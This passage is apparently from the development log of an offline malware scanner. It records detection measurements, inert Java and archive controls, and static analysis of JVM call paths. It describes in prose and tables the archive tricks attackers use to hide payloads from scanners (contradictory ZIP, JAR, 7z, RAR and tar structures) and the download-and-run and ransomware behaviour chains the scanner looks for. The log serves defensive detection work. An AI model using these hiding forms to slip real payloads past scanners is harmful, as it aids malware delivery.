apply. No live malware, remote reputation service or manual workflow was used.

#### CR-77. Development comparison on the first draw

Do not replace the original **5 to 10** observation above. Rechecking
the same 5,382 installed files on `f9eccc7` gave **12 alarms** (5,280
Clean, 90 Low, 11 Medium and one High), with 4,811 complete, 383 partial,
188 unsupported and zero scan errors. The 240 generated files were still
complete and Clean. Both sets kept their digests. The passes took 103
and three seconds respectively. Every score or status change since
`540e9d9` is below. The nine reviewed alarms were unchanged.

| Draw index | Before | After | Review of the change |
| ---: | ---: | ---: | --- |
| 1697 | 0 | 35 | 328 records including 275 classes. Matching launch declaration and class bytes. Package metadata previously hid startup. |
| 1772 | 10 | 45 | 1,155 records including 1,141 classes. Same launch evidence plus the existing 10-point limit for 655 skipped members. |

Both classes also contained the main method name and string-array
argument descriptor. Both results remain partial. This is an increase
in alarms on installed software. Execution potential is evidence worth
reviewing, not evidence that these are malicious programs.

#### CR-87. Follow-up on both draws

[The alarm review](ALARM_REVIEW.md) identifies each contributor, the
contents and both member limits on the 22 remaining alarms. It also
tracks the six historical alarms that had already cleared. Both draws
are development data for this follow-up. The original results stand.

The new page was initially missing from the README documentation
map. The suite on `6d3c961` failed one documentation test. After the
link correction, all five safe parts passed at `368e166` (6,482 passed,
60 skipped, four deselected). Both ordinary lists, the four probe groups
and 16 review cases matched the previous detection baseline.

#### CR-88. Java class evidence (2026-12-28)

See the [read-only class audit](ALARM_REVIEW.md) for the 10,557 records,
the limits and all eight declared launchers. Tests distinguish observations
in the constant pool from invocation instructions. Two inert launcher
controls changed from 35 to 10. A separate ordinary-member inspection
limit, extra payload or unrecognized code prevents a reduction.

On `81ee76a` there were no score, contribution, status, verdict or
rule differences from `f9eccc7` on either installed draw (12 of
5,382 and 10 of 4,450) or either set of 240 generated reports. All
their digests were stable. The 7,681-path and 284-path lists were
unchanged at 18 and zero alarms. All four probe groups and the 16
review cases matched. No attack imitation or review case dropped a
band (515 of 539 and 16 of 16 at Medium or above). Three of 327
ordinary imitations were at least Medium.

Verification on `81ee76a` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,542 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-89. Script link fields and the limited JAR (2026-12-28)

On `86ba05b` only one of the two development draws' 9,832 results
changed. B1991 went from 55 to 35. The erroneous download contribution
disappeared, the executable contribution remained and the status stayed
partial. B2003 kept its 100. The [evidence review](ALARM_REVIEW.md)
describes both cases and the limits of the second pass. All 744 focused
checks passed. The development counts remained 12 of 5,382 and 10 of
4,450. The two sets of 240 generated files remained at zero. All four
sets had stable content digests.

The main and additional lists still had 18 of 7,681 and zero of 284
at Medium or above. Contributions, verdicts, scores, statuses and rules
matched the previous measurement. The four probe groups and the 16
review cases also matched. There were 515 of 539 attack imitations,
16 of 16 review cases and 3 of 327 ordinary imitations at Medium or
above. No attack or review case dropped a band.

Verification on `86ba05b` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,607 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-90. Independent archive launchers (2026-12-28)

The [archive review](ALARM_REVIEW.md) records the two original
launcher decisions and the 218 focused checks. On `66a2db7` the newly
added tar imitations kept the 35-point program finding, previously absent.
Neither generic project companions nor remarks cancelled forwarding.
A descriptor supplies one supporting kind for standalone programs.

From `86ba05b` to `66a2db7` there were no score, verdict, reason,
status or rule changes across the 7,681 paths, 284 additional paths,
5,382 and 4,450 development files or the two sets of 240 generated
reports. No previously removed alarm returned. The alarm counts were
18, zero, 12, 10, zero and zero respectively. All 866 imitations and
16 review cases matched their prior results. There were no lower bands
among the 539 attack imitations (515 at least Medium) or 16 review
cases (16 at least Medium). Three of 327 ordinary imitations reached
Medium. No archive program was executed.

Verification on `66a2db7` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,633 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-91. Independent Java class coverage (2026-12-28)

The general 500-member extraction and 25-member deep scan are separate
limits. On the 20 JARs only 4,304 of 10,557 available class records
were read by the original scanner. The first test on a small extractor
budget read 2 of 522 and missed the final call. Of 17 new checks, 15
failed. The archive bomb and unsafe path controls held. The first fix
charged a refused record to the class byte count (638 against 600).
A monitored reader now confirms the refused member is never opened.
The focused run passed 299 tests. The duplicate name warning is expected.

The independent reader streams one class at a time. It reuses already
extracted bytes and charges additional inflation to the parent. The
normal limits are 16,384 directory records, 4,096 classes, 2 MiB per
class, 32 MiB in total, a 96 MiB estimated workspace and 12 seconds
per JAR. The existing archive expansion and path checks still apply.
The estimate bounds data structures and temporary allocations. It is
not a ceiling on whole-process resident memory. Damaged, ambiguous,
encrypted and unsupported entries cannot qualify for a reduction.

The isolated reader covered all 10,557 classes in 6.52 s, including
3,456 in the largest JAR. A second trial doubled count, aggregate bytes,
directory and time limits and raised workspace to 128 MiB. It read the
same 10,557 in 5.92 s. Two JARs contained no classes. A completed class
read does not settle other members or explain the invocations. The
next step is to follow calls from the entry point and initializers.

The 40 new inert records combine five behaviours with eight routes
(direct, indirect lookup, split data, nested package, helper class,
static initializer, thread and padding). They contain symbolic data
and intentionally unusable method descriptions. Before the change 35
scored 35 and five scored 45. No Java process was used.

For this and the following measurements each file gets a fresh offline
scanner process on macOS with Python 3.14.2. Times cover one scan after
initialization. Peak RSS is the process high-water mark including imports
and initialization. These are paired observations, subject to scheduling
and cache noise. The original 20 JARs took 46.876 s (median 0.715 s,
maximum 21.226 s), peak 350.2 MiB or 225.7 MiB for those with classes.
A1666 and B1991 account for the two slowest scans and have no classes.
The two earlier tar archives took 0.754 s and peaked at 219.8 MiB.

At `fe993a5` the scanner reviewed 10,557 class records. The 20
JAR scans took 50.395 s in total, with a median of 0.738 s and
a maximum of 21.294 s. Peak resident memory was 349.6 MiB across
all 20 and 226.0 MiB for packages containing classes. The two
tar scans took 0.756 s together, with a peak of 220.4 MiB.
The same alarms remained at the same scores.

- JARs in draw A were 1666, 1697, 1772, 1782, 1813, 1846, 1864,
  1867, 1975, 2040 and 2044. A543 was the tar launcher.
- JARs in draw B were 1645, 1675, 1728, 1745, 1752, 1850, 1919,
  1991 and 2003. B872 was the tar executable.

No score, contribution, status, verdict or rule differences on the
7,681 and 284 paths, the two development draws or 480 generated
reports. The four probe groups and all 16 review cases matched. There
were 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases at Medium or higher. The 40 Java imitations
matched the original scores. No attack or review case dropped a band.

Verification on `fe993a5` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,694 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-92. JVM call sites and possible entry paths (2026-12-28)

Of 27 new graph tests the first 13 failed before implementation.
Later failures exposed inherited implementations, versioned bodies
overwriting earlier evidence, missing thread and callback targets,
unbounded work, and missing locations on opaque calls. Two final
fixtures exposed an overridden thread start and an interface fulfilled
through a different ancestor. The focused repeat passed 149 tests.

The static graph starts at each declared main method and conservatively
includes all class initializers. It considers overrides, interfaces,
lambda targets, threads and submitted tasks. A reference only, an
invocation instruction and a call on a potential entry path are
different observations. Unknown dispatch keeps other bodies possible.
A bounded example gives the class, method, byte offset and target.
This overapproximation establishes neither actual execution nor safety.
The implementation uses the JVM specification for
[method selection](https://docs.oracle.com/javase/specs/jvms/se21/html/jvms-5.html#jvms-5.4.6)
and [instruction encodings](https://docs.oracle.com/javase/specs/jvms/se21/html/jvms-6.html).

Across 92,016 methods, 27,851 were on modeled paths from these roots.
The eight launchers reached 2,956 of 4,576 (A1697), 3,566 of 10,232
(A1772), 1,279 of 1,788 (A1846), 152 of 228 (A1864), 41 of 85
(A2040), 73 of 317 (B1675), 1,570 of 4,905 (B1752) and 401 of 1,020
(B1850). All eight still had at least one unresolved path. Doubling the
class, byte, directory, time and two-million edge budgets and allowing
128 MiB of workspace read the same 10,557 records in 7.52 s in isolation.

A separate diagnostic raised the general member budgets to 4,096 in
private scanner instances only, retaining the 100 MiB aggregate byte
ceiling and bomb checks. The 6,396 extraction omissions in seven files
and 4,478 deep-scan omissions in 18 files fell to zero. This did not
make all formats supported. JAR wall time was 77.991 s, median 1.607 s,
peak 349.3 MiB. The two tar scans took 0.870 s. Every change was reviewed.

- A1772, A1782, B1728 and B1752 went from 45 to 35. A1867 went from
  65 to 55 and B1745 from 30 to 20. Only the ten-point omission reason
  disappeared. Script execution evidence remained in A1867 and B1745.
  B2003 went from a capped 100 to 95, retaining both program and name
  evidence. A1697 went from 35 to 50 with a member format mismatch.
- The status changed from partial to unsupported on A1697, A1772, A1782,
  A1813, A1846, A1864, A1867, A1975, B1645, B1675, B1728, B1745 and
  B1752 as the count limits were removed. No other statuses changed.
  B1745 was the only alarm crossing below Medium in the diagnostic.
  The production member limits and all points remain unchanged. Investigate
  the script evidence and the new format finding separately.

At `71be40b` the scanner reviewed 10,557 class records. The 20
JAR scans took 52.570 s in total, with a median of 0.802 s and
a maximum of 21.335 s. Peak resident memory was 349.4 MiB across
all 20 and 263.9 MiB for packages containing classes. The two
tar scans took 0.752 s together, with a peak of 221.0 MiB.
The same alarms remained at the same scores.

- JARs in draw A were 1666, 1697, 1772, 1782, 1813, 1846, 1864,
  1867, 1975, 2040 and 2044. A543 was the tar launcher.
- JARs in draw B were 1645, 1675, 1728, 1745, 1752, 1850, 1919,
  1991 and 2003. B872 was the tar executable.

No score, contribution, status, verdict or rule differences on the
7,681 and 284 paths, the two development draws or 480 generated
reports. The four probe groups and all 16 review cases matched. There
were 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases at Medium or higher. The 40 Java imitations
matched the original scores. No attack or review case dropped a band.

Verification on `71be40b` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,721 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-93. What reaches a Java call (2026-12-28)

All 25 initial argument tests failed. The first pass recovered straight
line literals, object aliases, concatenation recipes, array elements,
and arguments and return values across unambiguous internal calls.
On the installed JARs it explained only four of 1,030 call sites under
review. Of the 853 reflection-related sites, 554 occurred in methods
with exception handlers. The first implementation discarded those
methods. It also retained a first-iteration value at a loop header.

Six more failures in twelve controls led to a second approach. Decode
instruction boundaries, join agreeing values from forward paths, and
reset values at loop and exception entries. Both switch forms include
the default path. After an unknown instruction only fresh values can
supply new facts. Unmodeled code is never a reason to remove points.
One test exposed a malformed jump incorrectly reported as complete.
Three further failures concerned launch settings, a command list and a
fixed program with unknown arguments. A program name can now be shown
while its invocation remains unresolved. Origins omit credentials, paths
and queries. Neither command arguments nor raw bytecode enter the result.

The second isolated pass resolved 145 of the same 1,030 sites. Of these,
135 were related to reflection, seven to loading and three to native
libraries. These totals include method inspection and network operations
that may have no relevant argument. They are not counts of dangerous
actions. The second pass still had no complete process command among 13
sites or network target among 64. Intermediate results were measured
before the command-list correction. A fixed million-step budget and a
maximum internal call depth of eight bound the extra work. The workspace
limit is now 128 MiB for both graph and value analysis. The largest
graph consumed 80.6 MiB of the estimate and the corresponding initial
value index raised this to 97.7 MiB. Parent inflation limits did not
change. No constant by itself reduces any score.

In the first integrated run at `c8ec6bd`, the 20 JARs took 55.325 s,
peak RSS 349.3 MiB. A1772 had 32 visits to legacy subroutine instructions
reported as invalid control flow. All 1,141 records were read, but value
analysis was incomplete. Three additional tests failed. The revised
pass explores each return-address target and continuation with unknown
locals, without guessing a caller or recursively expanding subroutines.
Malformed offsets still invalidate the reading.

An installed script in the original list changed between runs. The saved
`71be40b` run had 18 alarms, the next run had 19 of 7,681. File 5576
went from 0 to 65 with download and execution markers. Rechecked all
eight newer paths on both revisions with matching content digests
before and after each scan. The script scored 65 on both and indices
6533, 6929, 7183, 7189, 7195, 7197 and 7206 all scored zero on both.
The historical bytes have not been reconstructed. The following
comparison uses the current file set.

Another 40 inert controls explicitly link sources, destinations and
actions in the same five families and eight routes. The initial scan
at `c8ec6bd` found 35 cases at 35 and five at 45. In the nested
cases the inner records are separate and the outer archive retains
its program finding.

With legacy continuations supported, the same analysis resolved 154
sites, up from 145. This includes 140 reflection-related lookups, 11
loaders and three native operations. The first safe suite on `c8ec6bd`
passed 6,770 before the subroutine repair, with 60 skipped and four
deselected. A focused repeat of the expanded member experiment found
two PNG-named members in A1697 with the same 1,633 leading ASCII bytes
and no intact PNG signature. Both contributed the same type mismatch.
Only one member's 15 points counted. No format exception was added.

At `d0fdcd1` the scanner reviewed 10,557 class records. The 20
JAR scans took 55.063 s in total, with a median of 1.095 s and
a maximum of 21.420 s. Peak resident memory was 349.5 MiB across
all 20 and 275.7 MiB for packages containing classes. The two
tar scans took 0.752 s together, with a peak of 221.2 MiB.
The same alarms remained at the same scores.

- JARs in draw A were 1666, 1697, 1772, 1782, 1813, 1846, 1864,
  1867, 1975, 2040 and 2044. A543 was the tar launcher.
- JARs in draw B were 1645, 1675, 1728, 1745, 1752, 1850, 1919,
  1991 and 2003. B872 was the tar executable.

No score, contribution, status, verdict or rule differences on the
7,681 and 284 paths, the two development draws or 480 generated
reports. The four probe groups and all 16 review cases matched. There
were 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases at Medium or higher. The 40 Java imitations
matched the original scores. No attack or review case dropped a band.
The 40 additional data-linked Java controls also retained their original scores.

Verification on `d0fdcd1` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,774 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-94. JVM sources and actions (2026-12-28)

There were 29 failures before the data-flow pass. A connection, a file
API and a process API can belong to three unrelated parts of a library.
For a linked finding, identify the source value, follow the relevant
operand through modeled transformations and local calls, and track
writes and subsequent uses of that same file in order. The model
distinguishes fresh temporary files, explicit overwrite, deletion and
rename. It discards pending writes at uncertain control-flow joins.
Its output consists of bounded call locations, separately from scores.

The pass checks a network read followed by a write and start, decoded
or decrypted data passed as code, output from encryption of a traversed
item followed by a move or deletion of that item, shell concealment
options, and writes to startup locations. A traversed item does not
establish the number of files affected. A separate path checks for an
archive asset read through a resource API and delivered to execution.
Missing, ambiguous and external resources cannot establish that link.
No matching chain does not establish the absence of such a path.

Seven additional controls failed against the first implementation.
Local or unrecognized URL streams were counted as downloads. A rename
could leave stale provenance or discard the moved file's provenance.
The name argument of a loader was confused with the bytes argument.
An embedded stream wrapped in a reader was lost. Tests cover those
cases, overwritten files, mixed inputs, unrelated operations, different
branches, helper calls and matching names in separate traces.

The 40 linked controls retain the earlier 35 or 45 points. Each of
the five families has a direct case, a split constant, helper, static
initializer, thread, indirect lookup, nested archive and padded archive.
An indirect target remains possible. The nested body is tested separately
as well as through the scanner. A count limit of 32 stops the padded
body before the final class. A separate 4,097-record case also stops at
the production budget and cannot earn a lower score.

The first value pass linked no complete resource copy and launch on
the 20 JARs. A second approach searches the bounded control-flow graph
for a path through resource input, output and use, then checks argument
identities on that path. Seven initial controls covered matching and
distinct files and buffers, separate branches, a loop without exit and
a returned file. The first search connected two JARs. A shorter catch
path discarded incoming operands in A2040. One new test failed. Trying
normal entry before isolated exception handlers restored the third path.
These are possible paths, independent of the score. The search can miss
other routes. It neither solves branch conditions nor infers the host
filesystem or the runtime choice of resource.

Two tests exposed a missing link through an interface or override with
only one package implementation. Ambiguous dispatch keeps all possible
calls in the graph and does not supply a unique operand. Two further
failures showed that an unknown writer could change a large buffer or a
decoded array before use. Both now lose their definite origin.

At `246a33c`, the full suite passed 6,911 tests (60 skipped, four
deselected). The 20 installed JARs still took 58.027 s with 349.6 MiB
peak resident memory. Looking past the scores showed a regression.
The value pass stopped at the memory bound in A1697 and B1728, and
at the step limit in A1846. All three had complete class reads. A2040
also lost its possible resource path. Invalidating a mutable receiver
at an unknown call had treated URL inspection as a possible rewrite.
One of two new URL controls failed. Observing the URL now preserves
its origin without passing the bytes to the displayed string. An
unknown receiver with a similarly named method still loses provenance.

Re-expanding repeated helpers exhausted the work budget. Two new tests
failed under smaller memory and instruction bounds. The first approach
reused calls on equal scalar inputs, excluding mutable objects and file
state. Two of the three JARs then completed. On A1697 even a separate
256 MiB, five-million-step diagnostic stopped on memory. Including
every ancestor in the key avoided reusing results across different
recursion decisions but two packages then exceeded one million steps.

Four more failures led to a second approach. Share the immutable
branch layout. Release frame and call-index charges when the frame
ends. Require the same remaining depth, arguments and recursion
decisions for every transitive call examined before sharing a result.
Fall back to another walk on uncertainty. Resource paths, mutable
inputs or results, writes in progress and changed inputs cannot reuse
a cached result. Limiting only the retained call summaries does not
stop the analysis. In the enlarged diagnostic A1697 now finished in
1,542,266 steps before removing irrelevant ancestors from the check.
With the original bounds, the three isolated repeats took 874,147
(A1697), 156,836 (A1846) and 192,517 (B1728) steps. The focused repeat
passed 120 tests.

A1975 and A2044 had possible paths from class resource input through
file output to a native load. A2040 had a possible path from a class
loader resource URL through a stream copy to a native load. In all
three the resource name remains unknown. None establishes which
archived program was selected or what it would do.

The input stability check stopped the first repeat of both development
draws. Three installed gzip archives had changed since the previous run.
Preserve the old digest lists. The new digests were measured on
`f9eccc7`, `246a33c` and the corrected implementation. All three versions
on matching bytes returned 35 for A543, zero for A807 and 35 for B872.
The exact contribution sets and partial statuses matched the historical
ones. A543 and B872 each gained one byte of member content in total.
A543 still forwards arguments seven times with two variable targets.
B872 still has a 933,600-byte native executable with 23 load commands
and an entry point. The repeat checked the revised content lists before
and after each scan. Retain both histories for exclusion from later
unseen measurements.

The final two cancellations on `b9d1ad3` on macOS reported no available
hosted runner, zero steps and no job log. The later `6bc36d6` passed all
17 hosted checks without a manual start.

Against CR-93 the same 1,030 process, network, code loading, native
and reflection argument sites were inspected. In A1772 one additional
reflection argument was constant (64 instead of 63), giving 155 in
total. No fully constant process command appeared. On this repeat the
slowest scans were A1666 (21.413 s) and B1991 (11.71 s), both with zero
class records. B2003 grew from 3.03 s to 5.60 s since the initial timing
and A1697 from 0.53 s to 2.40 s. The peak on JARs containing classes
rose from 225.7 MiB. These are observations on this machine.

At `0b83618` the scanner reviewed 10,557 class records. The 20
JAR scans took 56.092 s in total, with a median of 1.160 s and
a maximum of 21.413 s. Peak resident memory was 349.7 MiB across
all 20 and 275.3 MiB for packages containing classes. The two
tar scans took 0.754 s together, with a peak of 222.3 MiB.
The same alarms remained at the same scores.

- JARs in draw A were 1666, 1697, 1772, 1782, 1813, 1846, 1864,
  1867, 1975, 2040 and 2044. A543 was the tar launcher.
- JARs in draw B were 1645, 1675, 1728, 1745, 1752, 1850, 1919,
  1991 and 2003. B872 was the tar executable.

No score, contribution, status, verdict or rule differences on the
7,681 and 284 paths, the two development draws or 480 generated
reports. The four probe groups and all 16 review cases matched. There
were 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases at Medium or higher. The 40 Java imitations
matched the original scores. No attack or review case dropped a band.
The 40 additional data-linked Java controls also retained their original scores.

Verification on `0b83618` used `git diff --check`, the link and bidirectional
character checks, `ruff check .`, Bandit on the application trees at medium
severity, `mypy_ci.sh` and `strict_real.py` with mypy 2.5.0. Linux and Darwin
passed with 18 pre-existing win32 diagnostics in the separate Windows
type check. The strict count was 620. The five parts of `suite.py 5` passed
(6,922 passed, 60 skipped, 4 deselected). The exclusions in the handoff
apply. No live malware, remote reputation service or manual workflow was used.

#### CR-95. Explain Java evidence without changing the score (2026-12-28)

The first 19 tests had 18 failures. Thirteen reports lacked the
explanation. Five cases mislabeled send, read, close or type inspection.
The textual archive section and the optional Java result now use the
same bounded explanations. The first explanation also accompanies the
existing points. A declared entry identifies the program. A program
or script can also be present without that declaration.

The report distinguishes a connected path in code from an ability,
a reference without a call, an instruction without a known route and
an unresolved path. A connected static path is not evidence that the
program ran. Resource copies with a variable resource name remain
possible paths. An incomplete class read identifies the first failed
record when known. The separate general scan reports member omissions.
A worker snapshot before the member walk cannot certify the launcher.

Eight more failures covered attribution, the source and destination
calls on a path, a defanged origin without private arguments, pending
work and metadata. Four more covered inspection of method modifiers
and lookup context. At equal reachability the representative call now
prefers an invocation over a lookup. A method reference alone cannot
replace a reachable instruction. The focused repeat passed 578 with
five skips. No weight or indicator was changed.

On the first full comparison at `7f64662` the scores and statuses
matched. The safe suite passed 6,954 with 60 skipped and four deselected.
Reading the 20 explanations identified two more issues. Five reachable
abilities crowded a possible program launch out of A1772. The report
for B2003 still treated a method property as an indirect call. Six
additional tests failed, including one for an incomplete member scan
after successful class inspection. The revised summary retains the
most relevant potential actions without asserting they ran. It reports
partial general scans separately from unreadable class records.

At `9a8c78e` the scanner reviewed 10,557 class records. The 20
JAR scans took 55.828 s in total, with a median of 1.155 s and
a maximum of 21.284 s. Peak resident memory was 349.6 MiB across
all 20 and 275.6 MiB for packages containing classes. The two
tar scans took 0.746 s together, with a peak of 222.2 MiB.
The same 22 alarms remained at the same scores.

No score, contribution, status, verdict or rule differences on the
7,681 and 284 paths, the two development draws or 480 generated
reports. The four probe groups and all 16 review cases matched. There
were 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases at Medium or higher. No attack or review case
dropped a band.

Verification on `9a8c78e` used the same gates as CR-94. Linux and Darwin
type checks passed with 18 pre-existing win32 diagnostics. The strict
count was 620. The five parts of `suite.py 5` passed (6,960 passed, 60
skipped, 4 deselected). The logs were read again at the change of agent
before the push.

#### CR-97. Network destinations and socket data in Java calls (2026-12-28)

A datagram can carry its own destination, or none when its socket is
connected. The reader did not keep the two apart, and a file written from
a socket was not linked to a later launch of that file. Of 36 new tests
17 failed at `9a8c78e`; the other 19 hold conditions that already applied.

The reader now follows literal hosts, addresses and ports through address
objects, packets and `connect`. A packet that contradicts the connected
peer, a changed component, an unknown field and a received address remain
unknown. The stream of a socket counts as network input, so "read, save,
start" is a connected path in the same way as a download. Nothing is
resolved or contacted. No weight or indicator was changed.

There were no score, status, verdict or rule differences between `9a8c78e`
and `abf91d7` on the 7,681 and 284 paths, the two development draws
(12 of 5,382 and 10 of 4,450 at Medium or higher) or the 480 generated
reports. 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases stayed at Medium or higher, all in the same band.
All 80 Java controls kept their points. The connected paths, abilities and
resource paths of the 20 packages are identical, so this change clears no
alarm. The explanations of nine of them now also name a call whose target is
unknown when another call of the same kind has a known one. The 20 scans
took 56.091 s in total, with a median of 1.165 s, a maximum of 21.296 s and
a peak of 351.6 MiB.

The gates passed on `abf91d7`: links, bidirectional characters, ruff,
bandit, the Linux and Darwin type checks with 18 pre-existing win32
diagnostics, and a strict count of 620. The first run of the suite had one
failure in 6,996 tests: `test_a_stopped_or_dead_worker_takes_its_helpers_with_it`
for a `helperexit` worker that died, because the helper process still
existed after five seconds. CR-97 does not touch that code. The scenario
did not fail again in 65 repeats on this branch or in 65 on
`fix/runtime-safety`, and the repeated suite passed (6,996 passed, 60
skipped, 4 deselected). The cause of the single failure is not proven. It
is examined together with the review of #166 and #167.

#### CR-98. One reader for ZIP files that contradict themselves (2026-12-29)

A ZIP file says most things twice: in front of each member and once more
in the directory at its end. Archives and zipped documents were read with
Python's `zipfile`, which refuses the whole file for one odd record,
believes the last end mark and stops at the declared size. Unpackers are
more tolerant, and attacks use the difference:
[hundreds of joined archives with a shortened end record](https://thehackernews.com/2026/01/gootloader-malware-uses-5001000.html)
(GootLoader, 2026), [a wrong compression method](https://isc.sans.edu/diary/32786)
(CVE-2026-0866, 2026) and
[documents without their directory](https://any.run/cybersecurity-blog/corrupted-files-attack/)
(2024). A [study of 50 parsers](https://www.usenix.org/conference/usenixsecurity25/presentation/you)
lists 14 kinds of such contradictions.

146 imitated attacks, each with an alarm as an ordinary ZIP file, were
packed in 20 such forms and scanned at `abf91d7` and at `196fb14`.

| Form | Alarms before | Alarms now |
|---|---|---|
| an end mark, or a second directory, in the comment | 1, 5 | 146, 146 |
| 70,000 bytes behind the end | 1 | 146 |
| no end record | 2 | 146 |
| no directory | 10 | 144 |
| a harmless ZIP file behind it | 1 | 146 |
| version 9.9, reserved flag bit 5, bit 6 | 2, 48, 48 | 146 each |
| a declared size of one byte | 55 | 146 |
| a damaged name, extra field, ZIP64 locator | 1 each | 146 each |
| the other seven | 146 each | 146 each |

Without a directory two alarms are missing: in one file the change itself
cuts the attack away, in the other the finding is the hidden attribute
that only the directory holds.

`engine/zip_reader.py` now reads ZIP files for the archive scan and for
all document readers. An ordinary file still goes to `zipfile`. In a
contradictory one the whole file is searched for records, every reading
of a member is kept, and its real content counts instead of the declared
size. The contradiction itself gives no points, but programs in such an
archive get no allowance for the software files around them. A damaged or
missing directory makes the scan `partial`. Document parts are now found
in any spelling (letter case, backslash, doubled or leading slash): of 30
respelled documents 17 had lost an indicator before, most of them with
the status `complete`, and none does now.

Of the 50 odd forms in the tests 40 are unpacked completely by at least one
of 7-Zip, bsdtar, unzip and ditto on this Mac. The other ten follow the
attacks and the study above. **Not tried: Word, Windows Explorer, WinRAR
and Java.**

Of 1,629 ordinary ZIP files 1,628 give the same members and the same
content as `zipfile` (389,296 members); the last one is an empty archive of
22 bytes. None counts as contradictory. Opening all of them takes 6.3 s
instead of 1.6 s, reading everything 13.8 s instead of 8.9 s. Of 16 files
built to cost time the slowest took 5.6 s (20 MB with 676,000 likely
headers), the others less than 0.8 s. 900,000 members open in 7.6 s
(`zipfile`: 2.3 s) with a peak of 627 MiB.

Known limits: more than about one million stored members use up the check
of their content and count as contradictory; a program that only a header
names, behind more than 40,000 others outside the sequence, is not
searched for and the scan is `partial`.

Addition of 2026-12-29: `zipfile.is_zipfile` raises an error on Python before
3.14 for an end record that names several disks, so such a file was not opened
as an archive there. The hosted checks with Python 3.9 and 3.12 found it with
five of the new tests; it is corrected, and the whole suite now also runs on
Python 3.9 before a push.

There were no score, status, verdict or rule differences between `9a8c78e`
and `196fb14` on the 7,681 and 284 paths, the two development draws
(12 of 5,382 and 10 of 4,450 at Medium or higher) or the 480 generated
reports. 515 of 539 attack imitations, 3 of 327 ordinary imitations and
16 of 16 review cases stayed at Medium or higher, all in the same band.

The gates passed on `196fb14`: links, bidirectional characters, ruff,
bandit and the Linux and Darwin type checks with 18 pre-existing win32
diagnostics. 7,375 tests passed, 60 skipped, 4 deselected. The strict count
is 621, one more than before, from one line of the new module; the next
change of the code corrects it.

#### CR-99. The class that Java starts, however a JAR hides it (2026-12-29)

A `.jar` counts as a program when the class that its manifest names is in
it. The scanner compared the two names. The launcher of the JDK does more
([launcher](https://raw.githubusercontent.com/openjdk/jdk/master/src/java.base/share/classes/sun/launcher/LauncherHelper.java),
[JAR reader](https://raw.githubusercontent.com/openjdk/jdk/master/src/java.base/share/classes/java/util/jar/JarFile.java)):
it takes the last of two equal lines, removes blanks, finds a class that is
stored as a folder entry or only for one version of Java, starts an agent,
a preloader or a window class first, and loads classes from other files that
the manifest or an index names.

22 forms of one symbolic package were scanned at `196fb14` and now. Fifteen
had no point before, all 22 have the 35 points of a program now. When the
class cannot be read or lies in another file, the manifest counts as the
program. The source of the launcher was read; **no Java was run**.

Known limits: a package whose class is nowhere and that names no other file
is broken and does not count. A library inside another archive is not looked
at once the limits of the scan are used up; the scan is `partial`.

#### CR-100, CR-101, CR-106, CR-109. One odd entry no longer hides the others (2026-12-29)

What an entry of an archive calls itself is a claim of its author: a link, a
folder, a device, an unknown kind. The scanner believed it and skipped the
content, or gave up the whole archive for one damaged or unknown entry.

| Form (a document with a macro or an inert script inside) | Before | Now |
|---|---|---|
| ZIP, 7z or RAR member marked as a link | 0, `complete` | 35 |
| 7z member marked as a folder or a reparse point | 0 | 35 |
| tar: device, pipe, unknown kind, second member of one name, zero block in front | 0, `complete` | 82 |
| disc image: a name that only one of its name lists has | 0 | 35 |
| disc image: a harmless name in the list that was read, a program in the other | 15 | 50 |
| 7z: one damaged or unknown entry | 0, `partial` | 82 |
| 7z: a filter that `py7zr` does not know (BCJ2, ARM64, Swap) | 35, `partial` | 100, `complete` |
| RAR: damaged first header | 0, `partial` | 82, `partial` |
| RAR: unknown block, unknown size, comment with a size, 8-bit letter | 0, `complete` | 82 |
| RAR: a quick-open list that differs from the files | 0 | 35 |
| RAR: a document or a script in a hidden NTFS stream | 0, `complete` | 82 or 35 |
| RAR: a stream whose path leads out of the folder | 0, `complete` | 80, `partial` |
| RAR: an older version of a file | 0 | 82 |
| RAR: a locked block behind the files | 0, `partial` | 20, `locked` |

